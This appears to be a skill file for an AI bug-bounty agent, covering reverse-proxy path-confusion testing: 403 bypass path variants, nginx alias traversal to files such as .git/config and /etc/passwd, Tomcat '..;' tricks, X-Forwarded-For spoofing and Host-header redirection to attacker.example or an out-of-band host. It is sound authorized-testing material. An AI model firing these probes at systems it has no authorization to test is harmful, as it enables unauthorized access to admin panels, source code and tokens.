---
name: proxy_path_confusion
description: Reverse-proxy and path-normalization flaws — 403/ACL bypass, nginx alias traversal and off-by-slash, ..; and matrix params on Tomcat/Spring, trusted-header spoofing, misrouting to internal backends
---

# Proxy Path Confusion and 403 Bypass

Most modern apps sit behind a chain: CDN → load balancer/WAF → reverse proxy
(nginx, Envoy, Traefik, HAProxy, ingress) → app server (Tomcat, Gunicorn, Node).
Each hop parses the path and headers differently. When the hop that **enforces**
access (deny `/admin`, require auth on `/internal`) reads the request differently
from the hop that **routes** it, you reach what was blocked.

## Attack surface

- Any `401`/`403` on a path that exists: `/admin`, `/actuator`, `/internal`, `/api/private`, `/manager/html`, `/server-status`, `/metrics`, `/debug`, `/.git`.
- Static-file locations served by nginx (`/static`, `/assets`, `/files`, `/media`).
- Microservice gateways that prefix-route (`/api/users/` → users-svc).
- Headers the edge sets and the app trusts: `X-Forwarded-For`, `X-Real-IP`, `X-Original-URL`, `X-Rewrite-URL`, `X-Forwarded-Prefix`, `X-Forwarded-Host`, `X-Forwarded-Proto`, `X-Forwarded-User`, `X-Auth-Request-*`, `X-Envoy-*`.

## Detection — probe and signal

Baseline: the blocked request's status, length and body. Signal = a **different**
response that serves the protected resource (not just a different error page).

### Path normalization

| Variant of `/admin` | Typical parser gap |
|---|---|
| `/admin/`, `/admin/.`, `//admin`, `/./admin`, `/admin/./` | trailing/duplicate slash and dot segments |
| `/%61dmin`, `/admin%2f`, `/%2fadmin`, `/admin%252f` | encoded chars decoded by one hop only |
| `/ADMIN`, `/Admin` | case-insensitive backend (IIS, some Spring configs) |
| `/admin;`, `/admin;foo=bar`, `/admin..;/`, `/public/..;/admin` | Tomcat/Jetty/Spring path parameters: proxy sees `/public/..;/admin`, Tomcat sees `/admin` |
| `/admin%00`, `/admin%20`, `/admin%09`, `/admin.json`, `/admin.css`, `/admin?`, `/admin#` | extension/suffix rules, null/space trimming |
| `/static/../admin`, `/static/%2e%2e/admin`, `/static/..%2fadmin` | traversal through an allowed prefix |
| `/admin/..%2f..%2f` with `merge_slashes off` | nginx vs backend disagreement |
| `/api/v1/../v2/admin` | gateway routes by prefix, backend resolves dot segments |
| `/admin` with `X-Original-URL: /admin` sent to `/` (and `X-Rewrite-URL`) | IIS/Symfony/Zend honour override headers |
| Method swap: `POST`/`HEAD`/`OPTIONS`/`TRACE`/`PATCH`, `X-HTTP-Method-Override: GET` | ACL only on GET |
| HTTP/1.0 without Host, absolute URI `GET http://internal/admin HTTP/1.1` | different vhost/routing |

### nginx specifics

| Probe | Signal |
|---|---|
| **Off-by-slash alias**: `location /static { alias /var/www/static/; }` → `/static../app/settings.py` | file outside the static dir returned (source code, `.env`) |
| `/static../.git/config`, `/files../etc/passwd` (one level) | same |
| `merge_slashes off` + `//` paths | auth location not matched |
| `$uri` in `proxy_pass`/`return` with `%0d%0a` | CRLF/header injection (see `header_injection`) |
| `proxy_pass http://backend$request_uri` vs `$uri` | double-decoding into the backend |

### Trusted-header spoofing

| Header | Signal |
|---|---|
| `X-Forwarded-For: 127.0.0.1` (also `X-Real-IP`, `X-Client-IP`, `True-Client-IP`, `Forwarded: for=127.0.0.1`, `X-Originating-IP`) | IP-allowlisted admin opens |
| `X-Forwarded-User: admin`, `X-Remote-User`, `X-Auth-Request-Email`, `X-Authenticated-User` | app trusts an auth header the proxy should set and strip |
| `X-Forwarded-Host: internal` / `Host: localhost` | routed to an internal vhost |
| `X-Forwarded-Prefix: /admin` | path prefix trusted |

### Misrouting

| Probe | Signal |
|---|---|
| `Host: <internal service name>` (from JS, errors, `Via`, k8s naming) | response from a different backend |
| `/api/users/..%2f..%2finternal-svc/` | gateway forwards to another service |
| `GET @internal/path`, `GET /path@evil.tld` in proxy_pass-to-variable setups | SSRF through the proxy (see `ssrf`) |

Automate the matrix rather than hand-typing it: `ffuf` with a variant wordlist on
the path segment (`-mc all -fs <baseline size>`), and `httpx -path` for many hosts.
Reference: `search_payload_reference(query="403 bypass nginx", topic="reverse_proxy")`.

## Real-world patterns

`search_disclosed_reports(query="nginx alias traversal")`, `query="403 bypass"`, `query="reverse proxy"`:

- QIWI #455858, Mail.ru #446330 — nginx alias traversal.
- GSA #268382 — nginx misconfiguration served PHP source code.
- Kindred #1632973 — reverse-proxy misconfiguration led to 1-click account takeover.
- Shopify #429617 — reverse-proxy misroute leaked an `X-Shopify-Access-Token` header.
- Mail.ru #1056676 — bypassing the reverse proxy to reach admin.
- Informatica #1004007 — `..;` bypass reached Tomcat scripts unauthenticated.

## Tells from disclosed reports

- **`..;/` after a public prefix is the paying path trick on Java backends.** `https://host/..;/examples/servlets/servlet/SessionExample` reached Tomcat example servlets (source view, session manipulation) behind a proxy that only filtered the plain path (Informatica #1004007); LINE's admin pages were reached the same way after an nginx proxy-path "fix" (#988877). Probe `/..;/`, `/x/..;/manager/html`, `/;/admin` and check for Tomcat default apps (`/examples`, `/manager`, `/host-manager`).
- **Off-by-slash alias is detectable in two requests.** If `/static/x.js` works, request `/static../` and `/static../.git/config` (vulners.com `/static../monit/COPYING` #317201; nodejs.org `/metrics../.bashrc` #1650273). Look for `autoindex on` directories, which show up in the traversal output once the alias is escaped.
- **Method and body changes beat path tricks on some 403s.** `curl -H "Content-Length: 0" -X POST` returned 200 where GET returned 403 (DoD #991717). Try POST with empty body, `HEAD`, and `X-HTTP-Method-Override` before long wordlists.
- **IP-allowlist headers keep working across fixes.** `X-Forwarded-For: 127.0.0.1` reopened `/pagespeed-global-admin/` after a previous patch (Palo Alto Software #1070889, a bypass of #870709); `X-Forwarded-For: 127.0.0.1:80` opened `/nginx_status/` (Acronis #1224089, $250); Yelp's Business app backend returned `/status` and `swagger.json` only with the header (#1011767); Snapchat's studio app config path (#382678, $500). When one header variant is blocked, try `X-Forwarded-For` with port, `X-Real-IP`, `X-Originating-IP`, `Client-IP`.
- **Prefix routing breaks auth-request decisions.** On ingress-nginx with `auth-url`, `GET /public-service/..%2Fprotected-service/protected` sent the auth service an `X-Original-Url`/`X-Auth-Request-Redirect` that did not match what the backend finally received (Kubernetes #1357948). Where a gateway asks a separate service "is this allowed?", send the encoded-traversal form and compare what each side sees.
- **A Host or X-Forwarded-Host the proxy trusts becomes a fetch.** Shopify's `/admin/api/graphql` fetched `${Host}/admin/api/graphql` with the proxy's headers, leaking `X-Shopify-Access-Token` to the attacker's server ($1,000, #429617). Slack's `files.slack.com` honoured `X-Forwarded-Host: files.slack.com@attacker.example` and returned a 302 to the attacker, with a backend request to the supplied host (#727330). Point the Host/`X-Forwarded-Host` at your OOB name and watch for inbound requests with injected headers.
- **Unfronted origin = no WAF.** Origin IPs found through Censys/certificate search let reporters bypass Cloudflare rules entirely (SMTP2GO #1536299, $100); usually low and often out of scope, but it explains why a WAF-only 403 is not a control (curl with `--resolve host:443:<origin-ip>`).
- **Ingress controllers are a config-injection target, not only a path-confusion one.** `spec.rules.http.paths.path` and annotations such as `permanent-redirect` were injected into `nginx.conf` for RCE and service-account token theft on ingress-nginx ($2,500 each, #1620702, #1728174, #2039464); only relevant when you can create Ingress objects.
- **Fixes regress.** Several accepted reports are explicit bypasses of an earlier patch (#1070889, Apache 2.4.49 `Alias` traversal #1394916 shipped by a normalization change). If a path trick is blocked, test its siblings before concluding the hole is closed.

## Proof standard

- Baseline request (403/401) and the bypass request side by side, identical except for the variant, with the bypass returning **protected content** (admin UI data, config, source, internal API response).
- Show what that access enables (read users, change settings, credentials in a file). A bypass to an empty page or a login form is not impact.
- For trusted-header spoofing, show the same request without the header is denied.

## Anti-patterns

- Treating a 200 from a catch-all SPA shell (`index.html` for every path) as a bypass. Compare bodies, not statuses.
- Reporting `/admin` returning 302 to login after a variant as "bypass".
- Reporting version banners (`Server: nginx/1.18`) as findings — feed them into `cve_queue` instead.
- Fuzzing thousands of variants per host at high rate; the matrix above is ~60 requests.
